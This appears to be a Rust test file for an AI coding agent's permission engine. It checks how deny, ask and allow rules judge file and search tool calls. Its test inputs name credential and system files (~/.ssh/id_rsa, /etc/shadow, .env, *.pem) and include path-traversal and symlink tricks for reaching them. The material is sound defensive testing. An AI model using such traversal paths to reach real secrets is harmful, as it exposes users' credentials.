        let v = p.decide("bash", &json!({"command": "rm x"}), Path::new(ROOT));
        assert_eq!(v.decision, Deny);
        assert_eq!(v.by.unwrap().source, Source::User);
        // Allows from both files apply.
        assert_eq!(bash(&p, "ls -la && git status"), Allow);
        // …and the other way round.
        let p = Policy::new(&user, &project, None);
        assert_eq!(bash(&p, "rm x"), Deny);
    }

    // ── file tools ──────────────────────────────────────────────────────

    #[test]
    fn path_patterns_relative_to_the_project() {
        let p = policy(&[], &[], &["write(secrets/**)", "edit(./config/*.toml)"]);
        assert_eq!(file(&p, "write", "secrets/key.pem"), Deny);
        assert_eq!(file(&p, "write", "secrets/a/b/c"), Deny);
        assert_eq!(file(&p, "write", "/work/proj/secrets/x"), Deny);
        assert_eq!(file(&p, "write", "src/secrets/x"), NoRule);
        assert_eq!(file(&p, "write", "/elsewhere/secrets/x"), NoRule);
        assert_eq!(file(&p, "edit", "config/app.toml"), Deny);
        // `*` stays within one path component.
        assert_eq!(file(&p, "edit", "config/sub/app.toml"), NoRule);
        // The rule names another tool.
        assert_eq!(file(&p, "read", "secrets/key.pem"), NoRule);
    }

    #[test]
    fn path_traversal_is_judged_by_where_it_lands() {
        let p = policy(
            &["read(docs/**)"],
            &[],
            &["read(/etc/**)", "read(src/secret.rs)"],
        );
        assert_eq!(file(&p, "read", "./a/../../../etc/passwd"), Deny);
        assert_eq!(file(&p, "read", "/work/proj/../../etc/shadow"), Deny);
        assert_eq!(file(&p, "read", "docs/../src/secret.rs"), Deny);
        assert_eq!(file(&p, "read", "src/./x/../secret.rs"), Deny);
        assert_eq!(file(&p, "read", "docs/../../other/docs/x"), NoRule);
        assert_eq!(file(&p, "read", "docs/a/../b.md"), Allow);
        assert_eq!(file(&p, "read", "docs/../README.md"), NoRule);
    }

    #[test]
    fn path_normalization_agrees_with_confine() {
        let root = Path::new(ROOT);
        for path in ["a/b", "./a/../b", "a/../../x", "/abs/../y", "a//b/./c"] {
            let ours = absolute(root, path);
            match tools::confine(root, path) {
                Ok(confined) => assert_eq!(ours, confined, "{path}"),
                Err(_) => assert!(!ours.starts_with(root), "{path}"),
            }
        }
    }

    #[test]
    fn bare_file_name_matches_in_any_directory() {
        let p = policy(&[], &["read(.env*)"], &["read(*.pem)"]);
        assert_eq!(file(&p, "read", ".env"), Ask);
        assert_eq!(file(&p, "read", ".env.local"), Ask);
        assert_eq!(file(&p, "read", "services/api/.env"), Ask);
        assert_eq!(file(&p, "read", "/somewhere/else/.env.prod"), Ask);
        assert_eq!(file(&p, "read", "src/env.rs"), NoRule);
        assert_eq!(file(&p, "read", "deep/dir/key.pem"), Deny);
        assert_eq!(file(&p, "read", "key.pem.txt"), NoRule);
    }

    #[test]
    fn home_and_absolute_patterns() {
        let p = policy(
            &["read(~/notes/**)", "read(/usr/share/doc)"],
            &[],
            &["read(~/.ssh/**)"],
        );
        assert_eq!(file(&p, "read", "/home/me/.ssh/id_rsa"), Deny);
        assert_eq!(file(&p, "read", "/home/me/notes/../.ssh/id_rsa"), Deny);
        assert_eq!(file(&p, "read", "/home/me/notes/todo.md"), Allow);
        assert_eq!(file(&p, "read", "/home/other/notes/todo.md"), NoRule);
        // A pattern naming a directory covers what is under it.
        assert_eq!(file(&p, "read", "/usr/share/doc/x/README"), Allow);
        assert_eq!(file(&p, "read", "/usr/share/doc"), Allow);
        assert_eq!(file(&p, "read", "/usr/share/docs"), NoRule);
        // `~` in an *argument* is not the home directory (the tools do not
        // expand it either).
        assert_eq!(file(&p, "read", "~/.ssh/id_rsa"), NoRule);
        // Without a home directory, `~/` patterns match nothing.
        let homeless = Policy::new(
            &perms(&["read(~/notes/**)"], &[], &[]),
            &Permissions::default(),
            None,
        );
        assert_eq!(file(&homeless, "read", "/home/me/notes/x"), NoRule);
    }

    #[test]
    fn parent_relative_patterns_resolve() {
        let p = policy(&["read(../sibling/**)"], &[], &[]);
        assert_eq!(file(&p, "read", "/work/sibling/a.rs"), Allow);
        assert_eq!(file(&p, "read", "../sibling/a.rs"), Allow);
        assert_eq!(file(&p, "read", "/work/proj/sibling/a.rs"), NoRule);
    }

    #[test]
    fn glob_characters_in_the_root_are_literal() {
        let root = Path::new("/work/pr[o]j*");
        let p = policy(&["read(src/**)"], &[], &[]);
        let at = |path: &str| p.decide("read", &json!({ "path": path }), root).decision;
        assert_eq!(at("src/a.rs"), Allow);
        assert_eq!(at("/work/proj/src/a.rs"), NoRule);
    }

    #[test]
    fn path_argument_aliases_and_missing_paths() {
        let p = policy(&["read(docs/**)"], &[], &["notebook_edit(*.ipynb)"]);
        let root = Path::new(ROOT);
        let d = |tool: &str, args: Value| p.decide(tool, &args, root).decision;
        assert_eq!(d("read", json!({"file_path": "docs/a.md"})), Allow);
        assert_eq!(
            d("notebook_edit", json!({"notebook_path": "n.ipynb"})),
            Deny
        );
        // No path: a pattern rule cannot vouch for the call.
        assert_eq!(d("read", json!({})), NoRule);
        assert_eq!(d("read", Value::Null), NoRule);
    }

    #[test]
    fn apply_patch_is_judged_on_every_path() {
        let patch = "--- a/src/a.rs\n+++ b/src/a.rs\n@@ -1 +1 @@\n-x\n+y\n\
                     --- /dev/null\n+++ b/secrets/new.txt\n@@ -0,0 +1 @@\n+z\n";
        let args = json!({ "patch": patch });
        let root = Path::new(ROOT);
        let d = |p: &Policy| p.decide("apply_patch", &args, root).decision;
        assert_eq!(d(&policy(&[], &[], &["apply_patch(secrets/**)"])), Deny);
        assert_eq!(d(&policy(&[], &["apply_patch(*.txt)"], &[])), Ask);
        // Allow needs every path covered.
        assert_eq!(d(&policy(&["apply_patch(src/**)"], &[], &[])), NoRule);
        assert_eq!(
            d(&policy(
                &["apply_patch(src/**)", "apply_patch(secrets/**)"],
                &[],
                &[]
            )),
            Allow
        );
        assert_eq!(d(&policy(&["apply_patch"], &[], &[])), Allow);
    }

    // ── directory tools ─────────────────────────────────────────────────

    /// What the rules say about a directory tool started at `path` — or,
    /// with none, at the project root.
    fn walk(policy: &Policy, tool: &str, path: Option<&str>) -> Decision {
        let mut args = json!({ "pattern": "x" });
        if let Some(path) = path {
            args["path"] = json!(path);
        }
        policy.decide(tool, &args, Path::new(ROOT)).decision
    }

    #[test]
    fn directory_tools_are_matched_on_the_path_they_start_from() {
        let p = policy(
            &[],
            &["tree(docs/internal)"],
            &["grep(secrets/**)", "ls(~/.ssh)", "glob(/etc/**)"],
        );
        // As `read` would be: relative to the project, where it lands.
        assert_eq!(walk(&p, "grep", Some("secrets/keys")), Deny);
        assert_eq!(walk(&p, "grep", Some("/work/proj/secrets/keys")), Deny);
        assert_eq!(walk(&p, "grep", Some("docs/../secrets/keys")), Deny);
        assert_eq!(walk(&p, "grep", Some("src")), NoRule);
        assert_eq!(walk(&p, "grep", Some("src/secrets")), NoRule);
        assert_eq!(walk(&p, "grep", Some("/elsewhere/secrets/keys")), NoRule);
        // Outside the project: `~/…` and absolute patterns.
        assert_eq!(walk(&p, "ls", Some("/home/me/.ssh")), Deny);
        assert_eq!(walk(&p, "ls", Some("/home/me/.ssh/keys")), Deny);
        assert_eq!(walk(&p, "ls", Some("../home/me/.ssh")), NoRule);
        assert_eq!(walk(&p, "ls", Some("../../home/me/.ssh")), Deny);
        assert_eq!(walk(&p, "glob", Some("/etc/ssl")), Deny);
        assert_eq!(walk(&p, "glob", Some("/usr")), NoRule);
        assert_eq!(walk(&p, "tree", Some("docs/internal/api")), Ask);
        assert_eq!(walk(&p, "tree", Some("docs/public")), NoRule);
        // A rule names its tool.
        assert_eq!(walk(&p, "glob", Some("secrets/keys")), NoRule);
        assert_eq!(file(&p, "read", "secrets/key.pem"), NoRule);
        // The JSON a pattern used to be matched on is not what it reads:
        // `grep` for the word "secrets" is not a search of `secrets/`.
        let args = json!({"pattern": "secrets/keys", "path": "src"});
        assert_eq!(p.decide("grep", &args, Path::new(ROOT)).decision, NoRule);
        // Only `path` is where the tools start: another spelling of it
        // changes nothing about a call that starts at the project root.
        let args = json!({"pattern": "x", "file_path": "src"});
        assert_eq!(p.decide("grep", &args, Path::new(ROOT)).decision, Deny);
    }

    #[test]
    fn a_walk_is_refused_for_what_it_would_come_to() {
        let p = policy(
            &[],
            &["tree(docs/internal)"],
            &["grep(secrets/**)", "ls(~/.ssh)", "glob(/etc/**)"],
        );
        // From above what the rule names, down into it.
        assert_eq!(walk(&p, "grep", None), Deny);
        assert_eq!(walk(&p, "grep", Some(".")), Deny);
        assert_eq!(walk(&p, "grep", Some("secrets")), Deny);
        assert_eq!(walk(&p, "grep", Some("/work")), Deny);
        assert_eq!(walk(&p, "glob", Some("/")), Deny);
        assert_eq!(walk(&p, "glob", Some("/etc")), Deny);
        assert_eq!(walk(&p, "tree", Some("docs")), Ask);
        assert_eq!(walk(&p, "tree", None), Ask);
        // …but not from beside it.
        assert_eq!(walk(&p, "grep", Some("src")), NoRule);
        assert_eq!(walk(&p, "glob", None), NoRule);
        assert_eq!(walk(&p, "tree", Some("src")), NoRule);
        // `ls` lists one directory: its entries, and nothing below them.
        assert_eq!(walk(&p, "ls", Some("/home/me")), Deny);
        assert_eq!(walk(&p, "ls", Some("/home")), NoRule);
        let p = policy(&[], &[], &["ls(build/**)", "tree(build/**)"]);
        assert_eq!(walk(&p, "ls", Some("build")), Deny);
        assert_eq!(walk(&p, "ls", None), NoRule);
        assert_eq!(walk(&p, "tree", None), Deny);

        // A bare name is a file in any directory: any walk may come to one.
        let p = policy(&[], &[], &["grep(*.pem)", "ls(.env*)"]);
        assert_eq!(walk(&p, "grep", None), Deny);
        assert_eq!(walk(&p, "grep", Some("src/deep")), Deny);
        assert_eq!(walk(&p, "grep", Some("certs/server.pem")), Deny);
        assert_eq!(walk(&p, "ls", Some("src")), Deny);
        // `*` stays within a component, in the glob and under the start.
        let p = policy(&[], &[], &["grep(src/*.key)", "tree(src/*/gen/**)"]);
        assert_eq!(walk(&p, "grep", Some("src")), Deny);
        assert_eq!(walk(&p, "grep", Some("src/sub")), NoRule);
        assert_eq!(walk(&p, "tree", Some("src/a")), Deny);
        assert_eq!(walk(&p, "tree", Some("src/a/gen/x")), Deny);
        assert_eq!(walk(&p, "tree", Some("src/a/lib")), NoRule);
        assert_eq!(walk(&p, "tree", Some("docs")), NoRule);

        // The verdict says which it was, and so does the refusal.
        let p = policy(&[], &[], &["grep(secrets/**)"]);
        let root = Path::new(ROOT);
        let inside = p.decide("grep", &json!({"path": "secrets/a"}), root);
        assert!(inside.notes.is_empty(), "{:?}", inside.notes);
        assert!(deny_refusal(&inside, root).contains("do not retry it in another form"));
        let above = p.decide("grep", &json!({}), root);
        assert_eq!(
            above.notes,
            ["`grep` from `.` would reach paths the rule names"]
        );
        let refusal = deny_refusal(&above, root);
        assert!(refusal.contains("`grep(secrets/**)`"), "{refusal}");
        assert!(
            refusal.contains("Start it from a directory the rule does not cover"),
            "{refusal}"
        );
    }

    /// What the rules say to a session that runs the call itself, under
    /// their screen.
    fn screened(policy: &Policy, tool: &str, path: Option<&str>) -> Decision {
        let mut args = json!({ "pattern": "x" });
        if let Some(path) = path {
            args["path"] = json!(path);
        }
        let root = Path::new(ROOT);
        policy.decide_as(tool, &args, root, Runs::Here).decision
    }

    #[test]
    fn a_search_its_session_runs_is_refused_only_where_it_starts() {
        let p = policy(
            &[],
            &["tree(docs/internal)"],
            &[
                "grep(secrets/**)",
                "grep(*.pem)",
                "ls(.env*)",
                "glob(/etc/**)",
            ],
        );
        // Judged whole — for somebody else to run — a search is refused for
        // what it would come to: every search of a directory, under a rule
        // that names a file in any.
        for start in [None, Some("src"), Some("src/deep")] {
            assert_eq!(walk(&p, "grep", start), Deny, "{start:?}");
            // Run under the screen of the same rules, it is not: the screen
            // leaves those paths out.
            assert_eq!(screened(&p, "grep", start), NoRule, "{start:?}");
        }
        assert_eq!(screened(&p, "ls", Some("src")), NoRule);
        assert_eq!(screened(&p, "glob", Some("/")), NoRule);
        // `secrets/**` is what is in `secrets`: a search of the directory
        // itself runs, and finds all of it left out.
        assert_eq!(screened(&p, "grep", Some("secrets")), NoRule);
        // Pointed at what a rule names, it is refused either way.
        for decide in [walk, screened] {
            assert_eq!(decide(&p, "grep", Some("secrets/keys")), Deny);
            assert_eq!(decide(&p, "grep", Some("certs/server.pem")), Deny);
            assert_eq!(decide(&p, "ls", Some(".env.d")), Deny);
            assert_eq!(decide(&p, "glob", Some("/etc/ssl")), Deny);
            // An ask rule asks for what the call would come to, once.
            assert_eq!(decide(&p, "tree", None), Ask);
            assert_eq!(decide(&p, "tree", Some("docs")), Ask);
            assert_eq!(decide(&p, "tree", Some("src")), NoRule);
        }
        // A rule for the whole tool, or one written for the arguments,
        // names no path to leave out: it refuses the call.
        let p = policy(&[], &[], &["tree", "grep(*\"path\":\"vendor*)"]);
        assert_eq!(screened(&p, "tree", None), Deny);
        let args = json!({"pattern": "x", "path": "vendor/a"});
        let root = Path::new(ROOT);
        assert_eq!(p.decide_as("grep", &args, root, Runs::Here).decision, Deny);
        // Allow rules are read as ever, and deny still comes first.
        let p = policy(&["grep(src/**)"], &["grep(src/gen/**)"], &["grep(*.pem)"]);
        assert_eq!(screened(&p, "grep", Some("src/lib")), Allow);
        assert_eq!(screened(&p, "grep", Some("src")), Ask);
        assert_eq!(screened(&p, "grep", Some("src/a.pem")), Deny);
    }

    /// `grep` shows what files hold: `read`'s rules hold for the path it is
    /// pointed at, whoever runs it. (Below that path, the screen of whoever
    /// runs it leaves the files out — see `screen`.)
    #[test]
    fn grep_is_not_pointed_at_what_read_may_not_open() {
        let p = policy(&[], &["read(*.key)"], &["read(.env*)", "read(vault/**)"]);
        for decide in [walk, screened] {
            assert_eq!(decide(&p, "grep", Some(".env")), Deny);
            assert_eq!(decide(&p, "grep", Some("web/.env.local")), Deny);
            assert_eq!(decide(&p, "grep", Some("vault/a")), Deny);
            assert_eq!(decide(&p, "grep", Some("id.key")), Ask);
            // From above, the search is not refused for it: under
            // `deny = ["read(.env*)"]` that would be every search.
            assert_eq!(decide(&p, "grep", None), NoRule);
            assert_eq!(decide(&p, "grep", Some("vault")), NoRule);
            assert_eq!(decide(&p, "grep", Some("src")), NoRule);
            // Names are not contents.
            for tool in ["glob", "ls", "tree"] {
                assert_eq!(decide(&p, tool, Some("vault/a")), NoRule, "{tool}");
            }
        }
        // The refusal names `read`'s rule, as a refused `read` would.
        let root = Path::new(ROOT);
        let verdict = p.decide("grep", &json!({"pattern": "x", "path": ".env"}), root);
        assert_eq!(verdict.by.as_ref().unwrap().rule, "read(.env*)");
        assert!(verdict.notes.is_empty(), "{:?}", verdict.notes);
        let refusal = deny_refusal(&verdict, root);
        assert!(refusal.contains("`read(.env*)`"), "{refusal}");
        assert!(refusal.contains("do not retry it in another form"));
        // Run by something that leaves nothing out, the search is refused —
        // or asks — for what it would come to as well.
        let p = policy(&[], &["read(*.key)"], &["read(vault/**)"]);
        let outside = |path: Option<&str>| {
            let mut args = json!({ "pattern": "x" });
            if let Some(path) = path {
                args["path"] = json!(path);
            }
            p.decide_as("grep", &args, root, Runs::Elsewhere)
        };
        assert_eq!(outside(None).decision, Deny);
        assert_eq!(
            outside(Some("vault")).notes,
            ["`grep` from `vault` would reach paths the rule names"]
        );
        assert_eq!(outside(Some("src")).decision, Ask);
        assert_eq!(outside(Some("src/a.key")).decision, Ask);
        for tool in ["glob", "ls", "tree"] {
            let verdict = p.decide_as(tool, &json!({"pattern": "x"}), root, Runs::Elsewhere);
            assert_eq!(verdict.decision, NoRule, "{tool}");
        }
        // A rule for all of `read` names no path.
        let p = policy(&[], &["read"], &["read"]);
        assert_eq!(walk(&p, "grep", Some(".env")), NoRule);
        // `grep`'s own allow rule does not lift `read`'s deny.
        let p = policy(&["grep"], &[], &["read(.env*)"]);
        assert_eq!(walk(&p, "grep", Some(".env")), Deny);
        assert_eq!(walk(&p, "grep", Some("src")), Allow);
    }

    /// `symbols` quotes the lines of the file it is pointed at: `read`'s
    /// rules hold for that file, by every name the path argument goes by.
    #[test]
    fn a_tool_pointed_at_a_file_is_held_to_reads_rules_for_it() {
        let p = policy(
            &["symbols"],
            &["read(*.key)"],
            &["read(.env*)", "read(vault/**)"],
        );
        let root = Path::new(ROOT);
        let at = |key: &str, path: &str| {
            let args = json!({"action": "outline", key: path});
            p.decide("symbols", &args, root)
        };
        for key in ["path", "file_path"] {
            assert_eq!(at(key, ".env").decision, Deny, "{key}");
            assert_eq!(at(key, "web/.env.local").decision, Deny, "{key}");
            assert_eq!(at(key, "vault/a.rs").decision, Deny, "{key}");
            assert_eq!(at(key, "src/../vault/./a.rs").decision, Deny, "{key}");
            assert_eq!(at(key, "/work/proj/vault/a.rs").decision, Deny, "{key}");
            assert_eq!(at(key, "id.key").decision, Ask, "{key}");
            // Its own allow rule is for what `read` may open.
            assert_eq!(at(key, "src/a.rs").decision, Allow, "{key}");
            assert_eq!(at(key, "vault").decision, Allow, "{key}");
        }
        // A search of the project is pointed at no file: what it comes to
        // is left out as it runs (see `screen`).
        let search = json!({"action": "search", "query": "x"});
        for runs in [Runs::Here, Runs::Child, Runs::Elsewhere] {
            assert_eq!(p.decide_as("symbols", &search, root, runs).decision, Allow);
        }
        // The refusal names `read`'s rule, as a refused `read` would.
        let verdict = at("path", ".env");
        assert_eq!(verdict.by.as_ref().unwrap().rule, "read(.env*)");
        assert!(deny_refusal(&verdict, root).contains("`read(.env*)`"));
        // A rule for all of `read` names no path, and one written for its
        // arguments names none either.
        let p = policy(&[], &["read"], &["read", "read(*\"path\":\".env\"*)"]);
        let args = json!({"action": "outline", "path": ".env"});
        assert_eq!(p.decide("symbols", &args, root).decision, NoRule);
    }

    /// A script asks for paths outside the project by name: `read`'s
    /// rules hold for those as for a `read` of them, and its `fs` is kept
    /// from the rest as it runs.
    #[test]
    fn a_script_is_not_granted_what_read_may_not_open() {
        let p = policy(
            &["node"],
            &["read(/srv/notes/**)"],
            &["read(~/.ssh/**)", "read(/etc/shadow)"],
        );
        let root = Path::new(ROOT);
        let node = |key: &str, path: &str| {
            let args = json!({"code": "1", key: [path]});
            p.decide("node", &args, root).decision
        };
        assert_eq!(
            p.decide("node", &json!({"code": "1"}), root).decision,
            Allow
        );
        for key in ["allow_read", "allow_write"] {
            assert_eq!(node(key, "/home/me/.ssh/id_rsa"), Deny, "{key}");
            assert_eq!(node(key, "/etc/shadow"), Deny, "{key}");
            assert_eq!(node(key, "/etc/../etc/shadow"), Deny, "{key}");
            assert_eq!(node(key, "/srv/notes/today"), Ask, "{key}");
            assert_eq!(node(key, "/srv/other"), Allow, "{key}");
            // A directory the rules name files in is not refused whole:
            // the script's `fs` leaves those files out.
            assert_eq!(node(key, "/home/me"), Allow, "{key}");
            assert_eq!(node(key, "/etc"), Allow, "{key}");
        }
        // The screen it runs under: every rule of `read`, less — for a
        // rule that asks — what the user was asked about.
        let args = json!({"code": "1", "allow_read": ["/srv/notes/today"]});
        let screen = p.screen("node", &args, root, Mode::AutoEdit).unwrap();
        assert!(screen.hides_file(Path::new("/home/me/.ssh/id_rsa")));
        assert!(screen.hides_file(Path::new("/etc/shadow")));
        assert!(screen.hides_file(Path::new("/srv/notes/other")));
        assert!(!screen.hides_file(Path::new("/srv/notes/today/a.md")));
        assert!(!screen.hides_file(Path::new("/work/proj/src/a.rs")));
    }

    /// An edit a CLI backend's own tool makes shows of the file what that
    /// tool likes: it is held to `read`'s rules, which atelier's own edit —
    /// that shows nothing it did not write — is not.
    #[test]
    fn an_edit_made_elsewhere_is_held_to_reads_rules() {
        let p = policy(
            &["edit", "multiedit", "notebook_edit", "apply_patch", "write"],
            &["read(notes/**)"],
            &["read(secrets/**)", "read(.env*)"],
        );
        let root = Path::new(ROOT);
        let decide = |tool: &str, args: Value, runs: Runs| p.decide_as(tool, &args, root, runs);
        let patch = |path: &str| json!({"patch": format!("--- a/{path}\n+++ b/{path}\n@@ -1 +1 @@\n-a\n+b\n")});
        for path in [
            "secrets/key.txt",
            ".env",
            "src/.env.local",
            "src/../secrets/a/b",
        ] {
            for (tool, args) in [
                (
                    "edit",
                    json!({"file_path": path, "old_string": "a", "new_string": "b"}),
                ),
                ("edit", json!({"path": path, "kind": {"type": "update"}})),
                ("multiedit", json!({"file_path": path, "edits": []})),
                (
                    "notebook_edit",
                    json!({"notebook_path": path, "new_source": "x"}),
                ),
            ] {
                let verdict = decide(tool, args.clone(), Runs::Elsewhere);
                assert_eq!(verdict.decision, Deny, "{tool} {path}");
                assert!(
                    verdict.by.unwrap().rule.starts_with("read("),
                    "{tool} {path}"
                );
                // Atelier's own, here or in a subagent: the allow rule's.
                for runs in [Runs::Here, Runs::Child] {
                    assert_eq!(
                        decide(tool, args.clone(), runs).decision,
                        Allow,
                        "{tool} {path}"
                    );
                }
            }
        }
        assert_eq!(
            decide("apply_patch", patch("secrets/key.txt"), Runs::Elsewhere).decision,
            Deny
        );
        assert_eq!(
            decide("apply_patch", patch("secrets/key.txt"), Runs::Here).decision,
            Allow
        );
        assert_eq!(
            decide("apply_patch", patch("src/a.rs"), Runs::Elsewhere).decision,
            Allow
        );
        // An ask rule of `read` asks, and what no rule names is as ever.
        let notes = json!({"file_path": "notes/a.md", "old_string": "a", "new_string": "b"});
        assert_eq!(decide("edit", notes, Runs::Elsewhere).decision, Ask);
        let open = json!({"file_path": "src/a.rs", "old_string": "a", "new_string": "b"});
        assert_eq!(decide("edit", open, Runs::Elsewhere).decision, Allow);
        // A `write` replaces the file: there is nothing of it to show.
        let write = json!({"file_path": "secrets/key.txt", "content": "x"});
        assert_eq!(decide("write", write, Runs::Elsewhere).decision, Allow);
    }

    /// A media tool sends the file it is given to a model and returns
    /// what the model made of it: `read`'s rules hold for every file such
    /// a call names.
    #[test]
    fn a_media_tool_is_held_to_reads_rules_for_its_files() {
        let p = policy(
            &["ocr", "transcribe", "image_edit"],
            &["read(calls/**)"],
            &["read(scans/**)", "read(*.pem)"],
        );
        let root = Path::new(ROOT);
        let decide = |tool: &str, args: Value| p.decide(tool, &args, root).decision;
        for tool in ["ocr", "depth", "transcribe", "isolate_voice"] {
            assert_eq!(
                decide(tool, json!({"path": "scans/id.png"})),
                Deny,
                "{tool}"
            );
            assert_eq!(
                decide(tool, json!({"file_path": "a/../scans/id.png"})),
                Deny,
                "{tool}"
            );
            assert_eq!(decide(tool, json!({"path": "calls/a.mp3"})), Ask, "{tool}");
        }
        assert_eq!(decide("ocr", json!({"path": "art/a.png"})), Allow);
        // Where the tool writes is not what it reads.
        let writes = json!({"path": "art/a.mp3", "output": "scans/a.txt"});
        assert_eq!(decide("transcribe", writes), Allow);
        // Every image of a list, and the mask.
        let edit = |image: Value, mask: Option<&str>| {
            let mut args = json!({"prompt": "x", "image": image});
            if let Some(mask) = mask {
                args["mask"] = json!(mask);
            }
            decide("image_edit", args)
        };
        assert_eq!(edit(json!("art/a.png"), None), Allow);
        assert_eq!(edit(json!("scans/id.png"), None), Deny);
        assert_eq!(edit(json!(["art/a.png", "scans/id.png"]), None), Deny);
        assert_eq!(edit(json!(["art/a.png", "calls/b.png"]), None), Ask);
        assert_eq!(edit(json!("art/a.png"), Some("scans/mask.png")), Deny);
        for frame in ["first_frame", "last_frame"] {
            let args = json!({"prompt": "x", frame: "scans/id.png"});
            assert_eq!(decide("video_generate", args), Deny, "{frame}");
        }
        assert_eq!(decide("video_generate", json!({"prompt": "x"})), NoRule);
        // A tool that makes a file and reads none is not held by `read`.
        assert_eq!(
            decide("image_generate", json!({"path": "scans/new.png"})),
            NoRule
        );
        assert_eq!(
            decide("speech", json!({"text": "x", "path": "a.pem"})),
            NoRule
        );
    }

    /// `semantic_search` quotes what it finds and sends it to a model:
    /// pointed at what `read` may not open it is refused, and from above
    /// it runs and leaves that out — or is refused whole where nothing
    /// would leave it out.
    #[test]
    fn a_search_by_meaning_is_held_to_reads_rules() {
        let p = policy(&[], &["read(*.key)"], &["read(vault/**)"]);
        let root = Path::new(ROOT);
        let search = |paths: Option<Value>, runs: Runs| {
            let mut args = json!({"query": "x"});
            if let Some(paths) = paths {
                args["paths"] = paths;
            }
            p.decide_as("semantic_search", &args, root, runs).decision
        };
        for runs in [Runs::Here, Runs::Child] {
            assert_eq!(search(None, runs), NoRule);
            assert_eq!(search(Some(json!(["src", "docs"])), runs), NoRule);
            assert_eq!(search(Some(json!(["vault"])), runs), NoRule);
            assert_eq!(search(Some(json!(["src", "vault/inner"])), runs), Deny);
            assert_eq!(search(Some(json!(["id.key"])), runs), Ask);
        }
        assert_eq!(search(None, Runs::Elsewhere), Deny);
        assert_eq!(search(Some(json!(["vault"])), Runs::Elsewhere), Deny);
        // The screen it runs under is `read`'s rules, the path the user
        // was asked about open to it.
        let args = json!({"query": "x", "paths": ["keys/id.key", "src"]});
        let screen = p
            .screen("semantic_search", &args, root, Mode::AutoEdit)
            .unwrap();
        assert!(screen.hides(&root.join("vault/a")) && screen.hides(&root.join("src/b.key")));
        assert!(!screen.hides(&root.join("keys/id.key")));
    }

    #[test]
    fn a_walk_is_allowed_when_all_it_reads_is_covered() {
        let p = policy(
            &[
                "grep(src/**)",
                "ls(docs)",
                "glob(~/notes)",
                "tree(src/*.rs)",
            ],
            &[],
            &[],
        );
        assert_eq!(walk(&p, "grep", Some("src")), Allow);
        assert_eq!(walk(&p, "grep", Some("src/a/b")), Allow);
        assert_eq!(walk(&p, "grep", None), NoRule);
        assert_eq!(walk(&p, "grep", Some("srcx")), NoRule);
        assert_eq!(walk(&p, "grep", Some("src/../docs")), NoRule);
        assert_eq!(walk(&p, "ls", Some("docs")), Allow);
        assert_eq!(walk(&p, "ls", Some("docs/sub")), Allow);
        assert_eq!(walk(&p, "ls", None), NoRule);
        assert_eq!(walk(&p, "glob", Some("/home/me/notes/2024")), Allow);
        assert_eq!(walk(&p, "glob", Some("/home/me")), NoRule);
        // Some of what is below `src` is not all of it.
        assert_eq!(walk(&p, "tree", Some("src")), NoRule);
        // A pattern for everything is one, as it was on the JSON arguments.
        for all in ["grep(*)", "grep(**)", "grep(/**)"] {
            let p = policy(&[all], &[], &[]);
            for start in [None, Some("src"), Some("/etc"), Some("../..")] {
                assert_eq!(walk(&p, "grep", start), Allow, "{all} from {start:?}");
            }
            let p = policy(&[], &[], &[all]);
            for start in [None, Some("src/a.rs"), Some("/etc")] {
                assert_eq!(walk(&p, "grep", start), Deny, "{all} from {start:?}");
            }
        }
        // Deny and ask come first, here as everywhere.
        let p = policy(&["grep(src/**)"], &["grep(src/gen/**)"], &["grep(*.pem)"]);
        assert_eq!(walk(&p, "grep", Some("src/lib")), Deny);
        let p = policy(&["grep(src/**)"], &["grep(src/gen/**)"], &[]);
        assert_eq!(walk(&p, "grep", Some("src")), Ask);
        assert_eq!(walk(&p, "grep", Some("src/lib")), Allow);
    }

    /// A file has nothing below it, and a link leads where `read` has it
    /// lead.
    #[test]
    fn a_walk_reads_files_and_links_as_read_does() {
        let dir = crate::testdir::root().join(format!("atelier-perm-walk-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("real")).unwrap();
        std::fs::write(dir.join("notes.txt"), "x").unwrap();
        std::fs::write(dir.join("real/key.pem"), "x").unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(dir.join("real"), dir.join("link")).unwrap();
        let decide = |p: &Policy, tool: &str, path: &str| {
            p.decide(tool, &json!({ "path": path }), &dir).decision
        };

        let p = policy(&["grep(*.txt)"], &[], &["grep(*.pem)"]);
        // A search of one file comes to no other.
        assert_eq!(decide(&p, "grep", "notes.txt"), Allow);
        assert_eq!(decide(&p, "grep", "real/key.pem"), Deny);
        assert_eq!(decide(&p, "grep", "real"), Deny);
        // One that is not there is taken for a directory.
        assert_eq!(decide(&p, "grep", "missing.txt"), Deny);

        // A deny rule is about the file, by whatever name a call reaches
        // it: through a link to the directory, or to the file.
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(dir.join("real/key.pem"), dir.join("key")).unwrap();
            let p = policy(&[], &[], &["grep(real/**)", "read(real/**)"]);
            assert_eq!(decide(&p, "grep", "real"), Deny);
            assert_eq!(decide(&p, "read", "real/key.pem"), Deny);
            assert_eq!(decide(&p, "read", "link/key.pem"), Deny);
            assert_eq!(decide(&p, "read", "key"), Deny);
            assert_eq!(decide(&p, "grep", "key"), Deny);
            assert_eq!(decide(&p, "grep", "link"), Deny);
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A directory of this test's own with `real/key.pem`, `link` → `real`
    /// and `key` → `real/key.pem`. Removed when dropped.
    #[cfg(unix)]
    struct Linked(PathBuf);

    #[cfg(unix)]
    impl Linked {
        fn new(name: &str) -> Linked {
            let dir = crate::testdir::dir(name);
            std::fs::create_dir_all(dir.join("real")).unwrap();
            // As a session names its project: links resolved.
            let dir = dir.canonicalize().unwrap();
            std::fs::write(dir.join("real/key.pem"), "x").unwrap();
            std::os::unix::fs::symlink("real", dir.join("link")).unwrap();
            std::os::unix::fs::symlink(dir.join("real/key.pem"), dir.join("key")).unwrap();
            Linked(dir)
        }

        fn decide(&self, p: &Policy, tool: &str, path: &str) -> Decision {
            p.decide(tool, &json!({ "path": path }), &self.0).decision
        }
    }

    #[cfg(unix)]
    impl Drop for Linked {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    /// A deny or an ask rule names a file, not a spelling of its path: a
    /// symlink on the way to the file does not take the call past it, in
    /// the call's path or in the rule's.
    #[cfg(unix)]
    #[test]
    fn a_rule_that_restricts_holds_where_a_symlink_leads() {
        let dir = Linked::new("links");
        let p = policy(&[], &["write(real/**)"], &["read(real/**)"]);
        for path in ["real/key.pem", "link/key.pem", "key", "./link/../key"] {
            assert_eq!(dir.decide(&p, "read", path), Deny, "{path}");
            assert_eq!(dir.decide(&p, "write", path), Ask, "{path}");
